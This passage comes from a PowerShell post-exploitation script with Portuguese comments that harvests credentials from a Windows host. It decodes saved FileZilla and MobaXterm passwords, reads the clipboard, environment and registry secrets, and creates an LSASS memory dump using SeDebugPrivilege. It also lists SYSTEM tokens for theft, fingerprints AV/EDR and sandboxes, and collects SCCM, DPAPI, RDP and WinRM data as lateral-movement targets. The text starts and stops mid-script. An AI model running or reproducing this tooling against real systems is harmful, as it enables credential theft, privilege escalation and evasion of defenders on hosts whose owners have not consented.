Try-Sec "SNMP COMMUNITY STRINGS" { $snmp = Get-ItemProperty "HKLM:\SYSTEM\CurrentControlSet\Services\SNMP\Parameters\ValidCommunities" -ErrorAction SilentlyContinue; if ($snmp) { $snmp | Out-File $Out -Append -Encoding utf8; $snmp.PSObject.Properties | Where-Object { $_.Name -notmatch '^PS' } | ForEach-Object { $perm = switch ($_.Value) { 1 {"READ ONLY"}; 4 {"READ WRITE"}; 2 {"READ WRITE"}; default {"valor $($_.Value)"} }; Add-Finding -Category "SNMP Community String" -Item $_.Name -Detail "Permissao: $perm" -Severity High } } }
Try-Sec "OUTLOOK / IMAP" { $outlookProfiles = "HKCU:\Software\Microsoft\Office\*\Outlook\Profiles\*\9375CFF0413111d3B88A00104B2A6676"; $found = Get-ChildItem $outlookProfiles -ErrorAction SilentlyContinue; if ($found) { $found | Select-Object PSPath | Out-File $Out -Append -Encoding utf8; foreach ($f in $found) { Add-Finding -Category "Outlook Profile Credential Blob" -Item $f.PSPath -Detail "Blob DPAPI - decrypt offline com hash do usuario" -Severity High } } }
Try-Sec "VARIAVEIS DE AMBIENTE COM SEGREDOS" { $rx = 'PASSWORD|PASSWD|PWD|SECRET|TOKEN|API_KEY|APIKEY|ACCESS_KEY|PRIVATE_KEY|CREDENTIAL'; Get-ChildItem Env: | Where-Object { $_.Name -match $rx -or $_.Value -match $rx } | ForEach-Object { "$($_.Name)=$($_.Value)" | Out-File $Out -Append -Encoding utf8; Add-Finding -Category "Secret Environment Variable" -Item $_.Name -Detail $_.Value -Severity High } }
Try-Sec "SENHAS EM REGISTRO (connection strings)" { $rx = 'password\s*=|pwd\s*=|connectionstring|secret\s*=|apikey\s*='; foreach ($rr in @("HKLM:\SOFTWARE","HKCU:\SOFTWARE")) { try { Get-ChildItem $rr -Recurse -ErrorAction SilentlyContinue -Depth 3 | ForEach-Object { $key = $_; try { $props = Get-ItemProperty $key.PSPath -ErrorAction SilentlyContinue; if ($props) { $props.PSObject.Properties | Where-Object { $_.Value -is [string] -and $_.Value -match $rx } | ForEach-Object { "$($key.PSPath) :: $($_.Name)=$($_.Value)" | Out-File $Out -Append -Encoding utf8; Add-Finding -Category "Registry Secret Value" -Item "$($key.PSPath)\$($_.Name)" -Detail $_.Value -Severity High } } } catch { } } } catch { } } }
Try-Sec "FILEZILLA / WINSCCP / MOBAXTERM / HEIDISQL" {
    foreach ($fz in @("$env:APPDATA\FileZilla\recentservers.xml","$env:APPDATA\FileZilla\sitemanager.xml") | Where-Object { $_ }) { if (Test-Path $fz) { "---- $fz ----" | Out-File $Out -Append -Encoding utf8; $content = Get-Content $fz -ErrorAction SilentlyContinue -Raw; if ($content) { $content | Out-File $Out -Append -Encoding utf8; $matches = [regex]::Matches($content, '(?s)<Server>(.*?)</Server>'); foreach ($sm in $matches) { $block = $sm.Groups[1].Value; $hostM = [regex]::Match($block, '<Host>([^<]+)</Host>'); $userM = [regex]::Match($block, '<User>([^<]+)</User>'); $passM = [regex]::Match($block, '<Pass[^>]*>([^<]+)</Pass>'); $host2 = if ($hostM.Success) { $hostM.Groups[1].Value } else { "?" }; $user2 = if ($userM.Success) { $userM.Groups[1].Value } else { "?" }; if ($passM.Success) { $b64 = $passM.Groups[1].Value; $plain = try { [System.Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($b64)) } catch { "(falha)" }; Add-Finding -Category "FileZilla Credential" -Item $host2 -Detail "User=$user2 Pass=$plain" -Severity Critical } } } } }
    $mobaIni = "$env:USERPROFILE\Documents\MobaXterm\MobaXterm.ini"; if (Test-Path $mobaIni) { $content = Get-Content $mobaIni -ErrorAction SilentlyContinue -Raw; if ($content) { $matches = [regex]::Matches($content, 'Passwords=([^\r\n]+)'); foreach ($m in $matches) { $enc = $m.Groups[1].Value.Trim(); $plain = $null; try { $plain = [WinEnumNative.MobaXterm]::Decrypt($enc) } catch { }; Add-Finding -Category "MobaXterm Credential" -Item $mobaIni -Detail "Enc=$enc Pass=$(if ($plain) { $plain } else { '(decrypt falhou)' })" -Severity High } } }
    $winscpIni = "$env:APPDATA\WinSCP.ini"; if (Test-Path $winscpIni) { $secretLines = Get-SecretLines -Path $winscpIni -Patterns @('Password','Passwd','Pwd','UserName','HostName'); foreach ($sl in $secretLines) { Add-Finding -Category "WinSCP Credential" -Item $winscpIni -Detail $sl -Severity High } }
}
Try-Sec "LOGS DE INSTALACAO COM SENHAS" -SkipOnQuick { $installDirs = @("C:\Windows\Panther","C:\Windows\Temp","$env:TEMP") | Where-Object { $_ }; $rx = 'password|senha|passwd|pwd=|secret|token|ProductKey|AdminPassword'; foreach ($id in $installDirs) { if (Test-Path $id) { $hits = Get-ChildItem $id -Recurse -File -Include *.log,*.txt,*.xml,*.inf -ErrorAction SilentlyContinue | Select-String -Pattern $rx -List -ErrorAction SilentlyContinue; if ($hits) { $hits | Select-Object Path,Line | Format-Table -AutoSize -Wrap | Out-File $Out -Append -Encoding utf8 -Width 4096; foreach ($h in $hits) { Add-Finding -Category "Install Log Secret" -Item $h.Path -Detail $h.Line.Trim() -Severity High } } } } }

# Tickets Kerberos em cache local -- TGS e TGT podem ser crackados offline via kerberoasting/AS-REP roasting
Try-Sec "KERBEROS TICKETS" {
    "=== klist (Kerberos tickets) ===" | Out-File $Out -Append -Encoding utf8
    klist 2>$null | Out-File $Out -Append -Encoding utf8
    # Parse tickets e destaca TGS (Service Tickets) que podem ser crackados
    $klist = klist 2>$null | Select-String 'Service'
    if ($klist) {
        foreach ($tk in $klist) {
            if ($tk -match '(\S+)\s+ServicePrincipalName') {
                Add-Finding -Category "Kerberos Ticket" -Item "TGS encontrado" -Detail "$($Matches[1]) -- pode ser crackado offline" -Severity Medium
            }
        }
    }
}

# Clipboard -- pode conter senhas copiadas pelo usuario
Try-Sec "CLIPBOARD" {
    "=== Conteudo do clipboard ===" | Out-File $Out -Append -Encoding utf8
    try {
        $clipText = [WinEnumNative.Clipboard]::GetText()
        if ($clipText -and $clipText.Length -gt 0) {
            if ($clipText.Length -gt 10000) {
                "[clipboard com $($clipText.Length) caracteres -- truncado a 500]" | Out-File $Out -Append -Encoding utf8
                $clipText.Substring(0, 500) | Out-File $Out -Append -Encoding utf8
                Add-Finding -Category "Clipboard" -Item "Conteudo sensivel detectado" -Detail "Clipboard contem dados ($($clipText.Length) chars) -- pode ser sensivel" -Severity High
            } else {
                $clipText | Out-File $Out -Append -Encoding utf8
                if ($clipText -match 'password|senha|pass|token|api_key|secret') {
                    Add-Finding -Category "Clipboard" -Item "Dado sensivel" -Detail "Clipboard contem keyword sensivel" -Severity Critical
                }
            }
        } else {
            "[clipboard vazio]" | Out-File $Out -Append -Encoding utf8
        }
    } catch { "[info] Clipboard: $($_.Exception.Message)" | Out-File $Out -Append -Encoding utf8 }
}

# LSASS Minidump -- se elevado + SeDebugPrivilege, cria dump de LSASS para extraction de credentials offline
Try-Sec "LSASS MINIDUMP" {
    if (-not $isElevated) {
        "[info] nao elevado -- LSASS dump nao e possivel" | Out-File $Out -Append -Encoding utf8
    } elseif ($NoDump) {
        "[info] -NoDump especificado -- pulando dump" | Out-File $Out -Append -Encoding utf8
    } else {
        try {
            # Habilita SeDebugPrivilege (necessario para abrir LSASS)
            if ([WinEnumNative.Privileges]::EnableSeDebugPrivilege()) {
                $lsassProc = Get-Process -Name lsass -ErrorAction SilentlyContinue | Select-Object -First 1
                if ($lsassProc) {
                    $dumpPath = Join-Path $DumpDir "lsass_$([System.DateTime]::Now.ToString('HHmmss')).dmp"
                    if ([WinEnumNative.ProcessDumper]::DumpProcess($lsassProc.Id, $dumpPath)) {
                        "[+] LSASS dump criado: $dumpPath" | Out-File $Out -Append -Encoding utf8
                        Add-Finding -Category "LSASS Dump" -Item "lsass.dmp" -Detail "Dump criado em $dumpPath -- pode ser crackado com secretsdump/pypykatz" -Severity Critical
                    } else {
                        "[!] Falha ao criar LSASS dump" | Out-File $Out -Append -Encoding utf8
                    }
                }
            } else {
                "[info] SeDebugPrivilege nao pode ser habilitado" | Out-File $Out -Append -Encoding utf8
            }
        } catch { "[info] LSASS dump: $($_.Exception.Message)" | Out-File $Out -Append -Encoding utf8 }
    }
}

# Tokens de outros usuarios -- se elevado, lista tokens acessiveis em memoria (token theft via DuplicateTokenEx)
Try-Sec "TOKENS DE OUTROS USUARIOS" {
    if ($isElevated) {
        "=== Processos de SYSTEM e servicos ===" | Out-File $Out -Append -Encoding utf8
        # Processos que geralmente sao SYSTEM e possuem tokens reutilizaveis
        $systemProcs = @('winlogon', 'lsass', 'services', 'csrss', 'smss', 'svchost', 'spoolsv', 'LogonUI')
        foreach ($procName in $systemProcs) {
            $procs = Get-Process -Name $procName -ErrorAction SilentlyContinue
            foreach ($p in $procs) {
                try {
                    $owner = (Get-CimInstance Win32_Process -Filter "ProcessId=$($p.Id)").GetOwner()
                    "Process=$procName (PID $($p.Id)) | Owner=$($owner.User) | Token pode ser duplicado" | Out-File $Out -Append -Encoding utf8
                    if ($owner.User -match 'SYSTEM|NT AUTHORITY') {
                        Add-Finding -Category "Token" -Item "$procName (PID $($p.Id))" -Detail "SYSTEM token acessivel -- potencial para token theft via DuplicateTokenEx" -Severity High
                    }
                } catch { }
            }
        }
    } else {
        "[info] sem privilegio elevado -- enumeracao de tokens de SYSTEM nao disponivel" | Out-File $Out -Append -Encoding utf8
    }
}

# ============================================================
# 12. DETECCAO -- avaliacao da postura defensiva do host
#    Politica de auditoria, logging PowerShell (ScriptBlock/Module), crash dumps (lsass.dmp = Critical),
#    BitLocker, Language Mode (FullLanguage vs ConstrainedLanguage)
# ============================================================
# Dump da politica de auditoria completa -- mostra o que esta sendo logado (sucesso/falha)
Try-Sec "POLITICA DE AUDITORIA" { auditpol /get /category:* 2>$null | Out-File $Out -Append -Encoding utf8 }
Try-Sec "LOGGING POWERSHELL" { $sbl = Get-ItemProperty "HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging" -ErrorAction SilentlyContinue; $ml = Get-ItemProperty "HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ModuleLogging" -ErrorAction SilentlyContinue; "ScriptBlockLogging: $($sbl.EnableScriptBlockLogging)" | Out-File $Out -Append -Encoding utf8; "ModuleLogging: $($ml.EnableModuleLogging)" | Out-File $Out -Append -Encoding utf8; if (-not $sbl.EnableScriptBlockLogging -and -not $ml.EnableModuleLogging) { Add-Finding -Category "Detection Gap" -Item "PowerShell Logging desabilitado" -Detail "ScriptBlock/Module Logging nao configurados" -Severity Info } }
Try-Sec "DUMPS DE CRASH" { foreach ($dp in @("C:\Windows\Minidump","C:\Windows\memory.dmp","$env:LOCALAPPDATA\CrashDumps") | Where-Object { $_ }) { if (Test-Path $dp) { if (Test-Path $dp -PathType Leaf) { $dumps = @(Get-Item $dp -ErrorAction SilentlyContinue) } else { $dumps = Get-ChildItem $dp -Recurse -ErrorAction SilentlyContinue -Include *.dmp }; if ($dumps) { $dumps | Select-Object FullName,Length | Out-File $Out -Append -Encoding utf8; foreach ($d in $dumps) { $sev = if ($d.Name -match 'lsass') { "Critical" } else { "Low" }; Add-Finding -Category "Crash Dump File" -Item $d.FullName -Detail "Tamanho: $($d.Length) bytes" -Severity $sev } } } } }
Try-Sec "BITLOCKER" { $bde = manage-bde -status 2>$null; if ($bde) { $bde | Out-File $Out -Append -Encoding utf8 } }
Try-Sec "PS LANGUAGE MODE" { $ExecutionContext.SessionState.LanguageMode | Out-File $Out -Append -Encoding utf8 }

# AV/EDR Detection: identifica produto de seguranca rodando (Defender, CrowdStrike, SentinelOne, etc.)
Try-Sec "AV / EDR DETECTION" {
    "=== Produtos de Seguranca ===" | Out-File $Out -Append -Encoding utf8
    $avProducts = @()

    # Windows Defender
    try {
        $mp = Get-MpPreference -ErrorAction SilentlyContinue
        if ($mp) {
            "Windows Defender: DisableRealtimeMonitoring=$($mp.DisableRealtimeMonitoring) | DisableBehaviorMonitoring=$($mp.DisableBehaviorMonitoring)" | Out-File $Out -Append -Encoding utf8
            $avProducts += "Windows Defender"
            if (-not $mp.DisableRealtimeMonitoring) { Add-Finding -Category "Hardening" -Item "Windows Defender" -Detail "Real-time protection ATIVO" -Severity Info }
        }
    } catch { }

    # WMI AntiVirusProduct (lista todos os AVs registrados)
    try {
        $wmiAV = Get-CimInstance -ClassName AntiVirusProduct -Namespace root/cimv2 -ErrorAction SilentlyContinue
        foreach ($av in $wmiAV) {
            $avProducts += $av.DisplayName
            $state = switch ($av.ProductState) {
                '0x1000000' { 'Desabilitado' }
                '0x1000001' { 'Desabilitado' }
                '0x1010000' { 'Ativo' }
                '0x1010001' { 'Ativo' }
                '0x1110000' { 'Ativo' }
                '0x1110001' { 'Ativo' }
                default { "Estado desconhecido ($($av.ProductState))" }
            }
            "$($av.DisplayName): $state" | Out-File $Out -Append -Encoding utf8
            Add-Finding -Category "Security Product" -Item $av.DisplayName -Detail "Estado: $state | ProductExecutable=$($av.PathToSignedProductExe)" -Severity Info
        }
    } catch { }

    # Verifica processos conhecidos de EDR
    "=== Processos de EDR (heuristico) ===" | Out-File $Out -Append -Encoding utf8
    $edrProcesses = @('csfalconservice', 'csagent', 'cbstream', 'winlogbeat', 'osquery', 'wintun', 'elastic-agent', 'carbonblack', 'sentinelone', 'crowdstrike', 'falcon', 'cylance', 'trendmicro', 'kaspersky')
    foreach ($edrProc in $edrProcesses) {
        $proc = Get-Process -Name $edrProc -ErrorAction SilentlyContinue | Select-Object -First 1
        if ($proc) {
            "$edrProc (PID $($proc.Id)) -> $($proc.Path)" | Out-File $Out -Append -Encoding utf8
            $avProducts += $edrProc
            Add-Finding -Category "EDR" -Item $edrProc -Detail "Processo detectado: $($proc.Path)" -Severity High
        }
    }

    if ($avProducts.Count -eq 0) {
        "[!] Nenhum produto de seguranca detectado (nao significa que nao ha EDR)" | Out-File $Out -Append -Encoding utf8
        Add-Finding -Category "Hardening" -Item "Nenhum AV detectado" -Detail "Host pode estar desprotegido ou com EDR invisivel" -Severity Medium
    }
}

# AMSI / ETW Status: verifica se AMSI e providers de ETW estao monitorando
Try-Sec "AMSI / ETW STATUS" {
    "=== AMSI (Antimalware Scan Interface) ===" | Out-File $Out -Append -Encoding utf8
    try {
        # Verifica AMSI no registro
        $amsiReg = Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\AMSI" -ErrorAction SilentlyContinue
        if ($amsiReg) {
            "AMSI encontrado no registro" | Out-File $Out -Append -Encoding utf8
            Add-Finding -Category "Detection" -Item "AMSI" -Detail "AMSI esta registrado -- pode interceptar execucao de scripts" -Severity Medium
        }
    } catch { }

    "=== ETW Providers ===" | Out-File $Out -Append -Encoding utf8
    # Providers de interesse para deteccao
    $providers = @(
        @{Name='Microsoft-Windows-Sysmon'; ID='5770385f-c22b-5261-6cb1-5da7ee0ca19e'}
        @{Name='Microsoft-Windows-PowerShell'; ID='a0c1853b-5c40-4b15-8766-3cf1c58f985a'}
        @{Name='Microsoft-Windows-WMI-Activity'; ID='1418ef04-b680-4873-9ac6-2b74fd7263d0'}
        @{Name='Microsoft-Windows-ProcessCreation'; ID='ffffffff-ffff-ffff-ffff-ffffffffffff'}
    )
    foreach ($prov in $providers) {
        $logman = logman query providers 2>$null | Select-String $prov.Name
        if ($logman) {
            "$($prov.Name): Ativo" | Out-File $Out -Append -Encoding utf8
            Add-Finding -Category "ETW" -Item $prov.Name -Detail "Provider detectado ativo" -Severity Medium
        }
    }
}

# AppLocker / WDAC: verifica se AppLocker ou Windows Defender Application Control estao em vigor
Try-Sec "APPLOCKER / WDAC" {
    "=== AppLocker Policy ===" | Out-File $Out -Append -Encoding utf8
    try {
        $appLockerPolicy = Get-AppLockerPolicy -Effective -ErrorAction SilentlyContinue
        if ($appLockerPolicy -and $appLockerPolicy.RuleCollections -and $appLockerPolicy.RuleCollections.Count -gt 0) {
            "AppLocker esta ATIVO" | Out-File $Out -Append -Encoding utf8
            foreach ($rule in $appLockerPolicy.RuleCollections) {
                "  $($rule.RuleCollectionType): $($rule.Count) rules" | Out-File $Out -Append -Encoding utf8
            }
            Add-Finding -Category "Hardening" -Item "AppLocker" -Detail "AppLocker esta em vigor -- restricoes de execucao em efeito" -Severity High
        }
    } catch { }

    "=== Windows Defender Application Control (WDAC) ===" | Out-File $Out -Append -Encoding utf8
    try {
        $ciPolicy = Get-CimInstance -Namespace root/Microsoft/Windows/CI -ClassName MDM_DeviceHealthAttestation_DeviceHealth_v01 -ErrorAction SilentlyContinue
        if ($ciPolicy) {
            "WDAC pode estar ativo" | Out-File $Out -Append -Encoding utf8
        }
        # Verifica registro do CI
        $ciReg = Get-ItemProperty "HKLM:\System\CurrentControlSet\Control\CI\Policy" -ErrorAction SilentlyContinue
        if ($ciReg) {
            "CI Policy encontrada no registro" | Out-File $Out -Append -Encoding utf8
            Add-Finding -Category "Hardening" -Item "WDAC/CI Policy" -Detail "Windows Defender Application Control pode estar ativo" -Severity High
        }
    } catch { }
}

# Credential Guard / VBS: se ativo, LSASS dump nao funciona
Try-Sec "CREDENTIAL GUARD / VBS" {
    "=== Device Guard / Credential Guard ===" | Out-File $Out -Append -Encoding utf8
    try {
        # Verifica Device Guard no registro
        $dgReg = Get-ItemProperty "HKLM:\System\CurrentControlSet\Control\DeviceGuard" -ErrorAction SilentlyContinue
        if ($dgReg) {
            "EnableVirtualizationBasedSecurity: $($dgReg.EnableVirtualizationBasedSecurity)" | Out-File $Out -Append -Encoding utf8
            if ($dgReg.EnableVirtualizationBasedSecurity -eq 1) {
                Add-Finding -Category "Hardening" -Item "Virtualization Based Security" -Detail "VBS esta ATIVO -- LSASS dump sera ineficaz" -Severity High
            }
        }
    } catch { }

    "=== Hyper-V / VBS Status ===" | Out-File $Out -Append -Encoding utf8
    try {
        $vbs = systeminfo 2>$null | Select-String 'Hyper-V|Virtual|Credential Guard'
        if ($vbs) { $vbs | Out-File $Out -Append -Encoding utf8 }
    } catch { }
}

# VM / Sandbox Fingerprint: detecta se esta em VM ou sandbox
Try-Sec "VM / SANDBOX FINGERPRINT" {
    "=== Deteccao de ambiente virtualizado ===" | Out-File $Out -Append -Encoding utf8
    $vmIndicators = @()

    # MAC address patterns
    $mac = (Get-NetAdapter -ErrorAction SilentlyContinue | Select-Object -First 1).MacAddress
    if ($mac) {
        $vmMacs = @('000c29', '00163e', '005056', '000d3a', '08002b', '080027', '001c42')
        foreach ($vmMac in $vmMacs) {
            if ($mac -match [regex]::Escape($vmMac)) { $vmIndicators += "MAC address ($vmMac) -- $($_ -match 'VMware' ? 'VMware' : 'Hyper-V/VirtualBox')" }
        }
    }

    # WMI Win32_ComputerSystemProduct
    try {
        $cs = Get-CimInstance Win32_ComputerSystem -ErrorAction SilentlyContinue
        $model = $cs.Model
        $vmModels = @('Virtual Machine', 'VirtualBox', 'KVM', 'Bochs', 'VMware Virtual Platform', 'VirtualPC', 'Parallels', 'QEMU')
        foreach ($vmModel in $vmModels) {
            if ($model -match [regex]::Escape($vmModel)) { $vmIndicators += "Model=$model (VM)" }
        }
    } catch { }

    # Dispositivos PCI
    try {
        $pci = Get-CimInstance Win32_PnPDevice -ErrorAction SilentlyContinue | Where-Object { $_.Description -match 'VMware|Virtual|Hyper-V|VirtualBox|QEMU' } | Select-Object -First 5
        if ($pci) { foreach ($p in $pci) { $vmIndicators += "Device: $($p.Description)" } }
    } catch { }

    if ($vmIndicators.Count -gt 0) {
        "VM/Sandbox detectado:" | Out-File $Out -Append -Encoding utf8
        foreach ($ind in $vmIndicators) { "  - $ind" | Out-File $Out -Append -Encoding utf8; Add-Finding -Category "VM Fingerprint" -Item $ind -Detail "Ambiente virtualizado detectado" -Severity Info }
    } else {
        "[info] Host nao apresenta indicadores obvios de VM/Sandbox" | Out-File $Out -Append -Encoding utf8
    }
}

# ============================================================
# 13. SCCM / MECM -- Microsoft Endpoint Configuration Manager
#     NAA (Network Access Account), task sequences, deployments
# ============================================================
Try-Sec "SCCM / MECM" {
    "=== SCCM / MECM Agent ===" | Out-File $Out -Append -Encoding utf8
    $sccmPath = "C:\Windows\ccm"
    if (Test-Path $sccmPath -ErrorAction SilentlyContinue) {
        "SCCM Agent encontrado em $sccmPath" | Out-File $Out -Append -Encoding utf8
        Get-ChildItem $sccmPath -ErrorAction SilentlyContinue | Select-Object Name,LastWriteTime | Format-Table -AutoSize | Out-File $Out -Append -Encoding utf8
        Add-Finding -Category "SCCM" -Item "Agent instalado" -Detail "Caminho: $sccmPath -- verificar configuracoes de deployments" -Severity Medium

        $smscfgPath = "C:\Windows\ccm\smscfg.ini"
        if (Test-Path $smscfgPath) {
            "[INFO] smscfg.ini encontrado" | Out-File $Out -Append -Encoding utf8
            Add-Finding -Category "SCCM" -Item "smscfg.ini" -Detail "Arquivo de configuracao pode conter NAA ou credenciais" -Severity High
        }
    }

    # NAA (Network Access Account) via WMI -- credencial usada pelo SCCM para acessar DP
    "=== SCCM NAA (Network Access Account) ===" | Out-File $Out -Append -Encoding utf8
    try {
        $naa = Get-CimInstance -Namespace root\ccm\policy\Machine\ActualConfig -ClassName CCM_NetworkAccessAccount -ErrorAction SilentlyContinue
        if ($naa) {
            foreach ($account in $naa) {
                $netUser = $account.NetworkAccessUsername
                "  NAA Username: $netUser" | Out-File $Out -Append -Encoding utf8
                Add-Finding -Category "SCCM NAA" -Item "Network Access Account" -Detail "Username=$netUser -- blob DPAPI pode ser decriptado com chave do host" -Severity Critical
            }
        } else {
            "[info] NAA nao encontrado via WMI" | Out-File $Out -Append -Encoding utf8
        }
    } catch { "[info] SCCM NAA: $($_.Exception.Message)" | Out-File $Out -Append -Encoding utf8 }

    # Task Sequences -- podem conter scripts e credenciais
    "=== SCCM Task Sequences ===" | Out-File $Out -Append -Encoding utf8
    try {
        $ts = Get-CimInstance -Namespace root\ccm\policy\Machine\ActualConfig -ClassName CCM_TaskSequence -ErrorAction SilentlyContinue
        if ($ts) {
            foreach ($t in $ts) {
                "  TaskSequence: $($t.Name) | Pkg=$($t.PKG_PackageID)" | Out-File $Out -Append -Encoding utf8
                Add-Finding -Category "SCCM" -Item "Task Sequence" -Detail "$($t.Name) -- pode conter scripts com credenciais" -Severity Medium
            }
        }
    } catch { }

    # Deployed packages -- software distribuido pelo SCCM
    "=== SCCM Deployed Packages ===" | Out-File $Out -Append -Encoding utf8
    try {
        $pkgs = Get-CimInstance -Namespace root\ccm\ClientSDK -ClassName CCM_Program -ErrorAction SilentlyContinue | Select-Object -First 20
        if ($pkgs) {
            foreach ($pkg in $pkgs) {
                "  Package: $($pkg.PackageName) | Program=$($pkg.ProgramID)" | Out-File $Out -Append -Encoding utf8
            }
        }
    } catch { }

    # Collection variables -- podem conter credenciais
    "=== SCCM Collection Variables ===" | Out-File $Out -Append -Encoding utf8
    try {
        $vars = Get-CimInstance -Namespace root\ccm\policy\Machine\ActualConfig -ClassName CCM_CollectionVariable -ErrorAction SilentlyContinue
        if ($vars) {
            foreach ($v in $vars) {
                "  Variable: $($v.Name)=$($v.Value)" | Out-File $Out -Append -Encoding utf8
                if ($v.Value -match 'password|secret|token|key') {
                    Add-Finding -Category "SCCM Variable" -Item $v.Name -Detail "Variavel com possivel credencial: $($v.Value)" -Severity High
                }
            }
        }
    } catch { }
}

# ============================================================
# 13b. ADVANCED RECON -- tecnicas avancadas de enumeracao
# ============================================================

# --- DPAPI Credential Manager blobs ---
Try-Sec "DPAPI CREDENTIAL BLOBS" {
    "=== DPAPI Credential Manager Blobs ===" | Out-File $Out -Append -Encoding utf8
    $credDirs = @(
        "$env:APPDATA\Microsoft\Credentials",
        "$env:LOCALAPPDATA\Microsoft\Credentials",
        "$env:SYSTEMROOT\System32\config\systemprofile\AppData\Local\Microsoft\Credentials",
        "$env:SYSTEMROOT\System32\config\systemprofile\AppData\Roaming\Microsoft\Credentials"
    ) | Where-Object { $_ }
    foreach ($dir in $credDirs) {
        if (Test-Path $dir) {
            $blobs = Get-ChildItem $dir -Force -ErrorAction SilentlyContinue
            foreach ($blob in $blobs) {
                $bytes = [IO.File]::ReadAllBytes($blob.FullName)
                $guidBytes = $bytes[36..51]
                $guidHex = ($guidBytes | ForEach-Object { $_.ToString('x2') }) -join ''
                "  Blob: $($blob.FullName) | Size=$($blob.Length) | MasterKeyGUID=$guidHex" | Out-File $Out -Append -Encoding utf8
                Add-Finding -Category "DPAPI Credential Blob" -Item $blob.Name -Detail "Path=$($blob.FullName) MasterKey=$guidHex -- decrypt com masterkey do usuario" -Severity High
            }
        }
    }
}

# --- Protect storage (IE/Outlook legacy DPAPI) ---
Try-Sec "DPAPI PROTECT STORAGE" {
    "=== DPAPI Protected Storage ===" | Out-File $Out -Append -Encoding utf8
    $protectDirs = @(
        "$env:APPDATA\Microsoft\Protect",
        "$env:APPDATA\Microsoft\Protect\$([Security.Principal.WindowsIdentity]::GetCurrent().User.Value)"
    ) | Where-Object { $_ }
    foreach ($dir in $protectDirs) {
        if (Test-Path $dir) {
            $keys = Get-ChildItem $dir -Force -Recurse -ErrorAction SilentlyContinue
            foreach ($k in $keys) {
                "  $($k.FullName) | Size=$($k.Length) | Modified=$($k.LastWriteTime)" | Out-File $Out -Append -Encoding utf8
            }
            $mkCount = ($keys | Where-Object { $_.Name -match '^[0-9a-f]{8}-' }).Count
            if ($mkCount -gt 0) {
                Add-Finding -Category "DPAPI Master Keys" -Item $dir -Detail "$mkCount master key(s) encontrado(s) -- usaveis com senha ou backup key do DC" -Severity Medium
            }
        }
    }
}

# --- Windows Vault (DPAPI) detalhado ---
Try-Sec "WINDOWS VAULT DETALHADO" {
    "=== Windows Vault (Web Credentials / Windows Credentials) ===" | Out-File $Out -Append -Encoding utf8
    $vaultDirs = @(
        "$env:LOCALAPPDATA\Microsoft\Vault",
        "$env:APPDATA\Microsoft\Vault"
    ) | Where-Object { $_ }
    foreach ($vd in $vaultDirs) {
        if (Test-Path $vd) {
            $schemas = Get-ChildItem $vd -Recurse -Force -ErrorAction SilentlyContinue
            foreach ($s in $schemas) {
                "  $($s.FullName) | $($s.Length) bytes" | Out-File $Out -Append -Encoding utf8
            }
            $vcrdFiles = $schemas | Where-Object { $_.Extension -eq '.vcrd' }
            if ($vcrdFiles.Count -gt 0) {
                Add-Finding -Category "Windows Vault" -Item $vd -Detail "$($vcrdFiles.Count) credential(s) em vault DPAPI" -Severity High
            }
        }
    }
}

# --- RDP saved connections ---
Try-Sec "RDP SAVED CONNECTIONS" {
    "=== RDP Saved Connections ===" | Out-File $Out -Append -Encoding utf8
    $rdpServers = Get-ItemProperty "HKCU:\Software\Microsoft\Terminal Server Client\Servers\*" -ErrorAction SilentlyContinue
    if ($rdpServers) {
        foreach ($s in $rdpServers) {
            $host_ = Split-Path $s.PSPath -Leaf
            $hint = $s.UsernameHint
            "  RDP: $host_ | User=$hint" | Out-File $Out -Append -Encoding utf8
            Add-Finding -Category "RDP History" -Item $host_ -Detail "UsernameHint=$hint -- lateral movement target" -Severity Medium
        }
    }
    $mru = Get-ItemProperty "HKCU:\Software\Microsoft\Terminal Server Client\Default" -ErrorAction SilentlyContinue
    if ($mru) {
        $mru.PSObject.Properties | Where-Object { $_.Name -match '^MRU\d+' } | ForEach-Object {
            "  MRU: $($_.Value)" | Out-File $Out -Append -Encoding utf8
        }
    }
    # .rdp files
    $rdpFiles = Get-ChildItem "$env:USERPROFILE\Documents","$env:USERPROFILE\Desktop","$env:USERPROFILE\Downloads" -Filter "*.rdp" -ErrorAction SilentlyContinue -Recurse -Depth 2
    foreach ($rf in $rdpFiles) {
        $content = Get-Content $rf.FullName -ErrorAction SilentlyContinue
        $fullAddr = ($content | Select-String 'full address' | Select-Object -First 1)
        $user = ($content | Select-String 'username' | Select-Object -First 1)
        "  RDP File: $($rf.FullName) | $fullAddr | $user" | Out-File $Out -Append -Encoding utf8
        Add-Finding -Category "RDP File" -Item $rf.Name -Detail "$fullAddr -- $user" -Severity Medium
    }
}

# --- WinRM / PSRemoting trustedhosts ---
Try-Sec "WINRM / PSREMOTING" {
    "=== WinRM / PSRemoting ===" | Out-File $Out -Append -Encoding utf8
    $winrmSvc = Get-Service WinRM -ErrorAction SilentlyContinue
    if ($winrmSvc) {
        "WinRM Service: $($winrmSvc.Status)" | Out-File $Out -Append -Encoding utf8
        if ($winrmSvc.Status -eq 'Running') {
            Add-Finding -Category "WinRM" -Item "WinRM Running" -Detail "PSRemoting habilitado -- lateral movement" -Severity Medium
        }
    }
    $trustedHosts = (Get-Item WSMan:\localhost\Client\TrustedHosts -ErrorAction SilentlyContinue).Value
    if ($trustedHosts) {
        "TrustedHosts: $trustedHosts" | Out-File $Out -Append -Encoding utf8
        if ($trustedHosts -eq '*') {
            Add-Finding -Category "WinRM" -Item "TrustedHosts=*" -Detail "Wildcard -- aceita conexao de qualquer host" -Severity High
        } else {
            Add-Finding -Category "WinRM" -Item "TrustedHosts" -Detail $trustedHosts -Severity Info
        }
    }
    # PSSession configs
    try {
        $configs = Get-PSSessionConfiguration -ErrorAction SilentlyContinue
        if ($configs) {
            foreach ($c in $configs) {
                "  PSSession: $($c.Name) | Permission=$($c.Permission)" | Out-File $Out -Append -Encoding utf8
            }
        }
    } catch { }
}

# --- Constrained Delegation / RBCD abuse candidates ---
Try-Sec "RBCD ABUSE CANDIDATES" {
    "=== Resource-Based Constrained Delegation (RBCD) ===" | Out-File $Out -Append -Encoding utf8
    try {
        $rbcdSearch = [adsisearcher]"(msDS-AllowedToActOnBehalfOfOtherIdentity=*)"
        $rbcdSearch.PropertiesToLoad.AddRange(@("cn","distinguishedname","msds-allowedtoactonbehalfofotheridentity"))
        $rbcdResults = $rbcdSearch.FindAll()
        foreach ($r in $rbcdResults) {
            $dn = ($r.Properties["distinguishedname"] | Select-Object -First 1)
